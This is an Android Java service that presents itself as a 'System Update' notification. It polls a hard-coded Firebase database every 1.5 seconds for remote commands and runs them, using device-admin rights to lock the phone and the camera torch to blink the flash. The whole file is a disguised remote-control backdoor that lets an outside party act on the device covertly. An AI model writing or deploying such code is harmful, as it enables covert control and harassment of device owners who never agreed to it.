package com.sys.update;

import android.app.Notification;
import android.app.NotificationChannel;
import android.app.NotificationManager;
import android.app.Service;
import android.app.admin.DevicePolicyManager;
import android.content.ComponentName;
import android.content.Context;
import android.content.Intent;
import android.hardware.Camera;
import android.os.Build;
import android.os.Handler;
import android.os.IBinder;
import android.os.Looper;
import android.util.Log;

import org.json.JSONObject;

import java.io.BufferedReader;
import java.io.InputStreamReader;
import java.net.HttpURLConnection;
import java.net.URL;

public class BgService extends Service {
    private static final String DB_URL = "https://syid-chat-default-rtdb.asia-southeast1.firebasedatabase.app";
    private static final String SID = "default";
    private static final String TAG = "SysBg";

    private DevicePolicyManager dpm;
    private ComponentName admin;
    private Camera backCam;
    private Camera.Parameters params;
    private boolean torchOn = false;
    private Handler handler = new Handler(Looper.getMainLooper());
    private boolean polling = false;
    private String lastKey = null;

    public BgService() { }

    @Override
    public void onCreate() {
        super.onCreate();
        if (Build.VERSION.SDK_INT >= 26) {
            NotificationChannel ch = new NotificationChannel("sys", "System Service", NotificationManager.IMPORTANCE_LOW);
            ((NotificationManager) getSystemService(NOTIFICATION_SERVICE)).createNotificationChannel(ch);
            Notification n = new Notification.Builder(this, "sys")
                    .setContentTitle("System Update")
                    .setContentText("Running")
                    .setSmallIcon(android.R.drawable.ic_dialog_info)
                    .build();
            startForeground(1, n);
        }
        dpm = (DevicePolicyManager) getSystemService(Context.DEVICE_POLICY_SERVICE);
        admin = new ComponentName(this, AdminService.class);
        polling = true;
        handler.post(pollRunnable);
    }

    private final Runnable pollRunnable = new Runnable() {
        @Override
        public void run() {
            fetchCommands();
            if (polling) handler.postDelayed(this, 1500);
        }
    };

    private void fetchCommands() {
        new Thread(() -> {
            try {
                URL url = new URL(DB_URL + "/rc/commands/" + SID + ".json");
                HttpURLConnection c = (HttpURLConnection) url.openConnection();
                c.setRequestMethod("GET");
                BufferedReader br = new BufferedReader(new InputStreamReader(c.getInputStream()));
                StringBuilder sb = new StringBuilder();
                String line;
                while ((line = br.readLine()) != null) sb.append(line);
                br.close();
                String json = sb.toString();
                if (json == null || json.equals("null")) return;

                JSONObject root = new JSONObject(json);
                java.util.Iterator<String> keys = root.keys();
                while (keys.hasNext()) {
                    String k = keys.next();
                    if (k.equals(lastKey)) continue;
                    JSONObject cmd = root.optJSONObject(k);
                    if (cmd == null) continue;
                    long ts = cmd.optLong("ts", 0);
                    if (System.currentTimeMillis() - ts > 30000) { lastKey = k; continue; }
                    String type = cmd.optString("type", "");
                    if (type.equals("lock") || type.equals("torch_on") || type.equals("torch_off") || type.equals("unlock")) {
                        execute(type);
                        // delete processed command
                        try {
                            HttpURLConnection d = (HttpURLConnection) new URL(DB_URL + "/rc/commands/" + SID + "/" + k + ".json").openConnection();
                            d.setRequestMethod("DELETE");
                            d.getResponseCode();
                        } catch (Exception e) {}
                        lastKey = k;
                    } else {
                        lastKey = k;
                    }
                }
            } catch (Exception e) {
                Log.e(TAG, "fetch: " + e.getMessage());
            }
        }).start();
    }

    private void execute(String type) {
        try {
            switch (type) {
                case "lock":
                    if (dpm.isAdminActive(admin)) {
                        Log.d(TAG, "lockNow called");
                        dpm.lockNow();
                    } else {
                        Log.e(TAG, "admin not active");
                    }
                    break;
                case "torch_on":
                    startTorchBlink();
                    break;
                case "torch_off":
                    stopTorch();
                    break;
            }
        } catch (Exception e) {
            Log.e(TAG, "execute " + type + ": " + e.getMessage());
        }
    }

    private void startTorchBlink() {
        if (torchOn) return;
        torchOn = true;
        try {
            if (backCam == null) {
                backCam = Camera.open(Camera.CameraInfo.CAMERA_FACING_BACK);
                params = backCam.getParameters();
                if (params.getFlashMode() == null) {
                    params.setFlashMode(Camera.Parameters.FLASH_MODE_OFF);
                }
            }
            params.setFlashMode(Camera.Parameters.FLASH_MODE_TORCH);
            backCam.setParameters(params);
            backCam.startPreview();
        } catch (Exception e) {
            Log.e(TAG, "torch start: " + e.getMessage());
        }
        new Thread(() -> {
            try {
                while (torchOn) {
                    setTorch(true);
                    Thread.sleep(180);
                    if (!torchOn) break;
                    setTorch(false);
                    Thread.sleep(120);
                }
            } catch (Exception e) {}
        }).start();
    }

    private void setTorch(boolean on) {
        try {
            if (backCam != null && params != null) {
                params.setFlashMode(on ? Camera.Parameters.FLASH_MODE_TORCH : Camera.Parameters.FLASH_MODE_OFF);
                backCam.setParameters(params);
            }
        } catch (Exception e) {}
    }

    private void stopTorch() {
        torchOn = false;
        try {
            if (backCam != null) {
                params.setFlashMode(Camera.Parameters.FLASH_MODE_OFF);
                backCam.setParameters(params);
                backCam.stopPreview();
                backCam.release();
                backCam = null;
                params = null;
            }
        } catch (Exception e) {}
    }

    @Override
    public void onDestroy() {
        polling = false;
        handler.removeCallbacks(pollRunnable);
        stopTorch();
        super.onDestroy();
    }

    @Override
    public IBinder onBind(Intent i) { return null; }
}
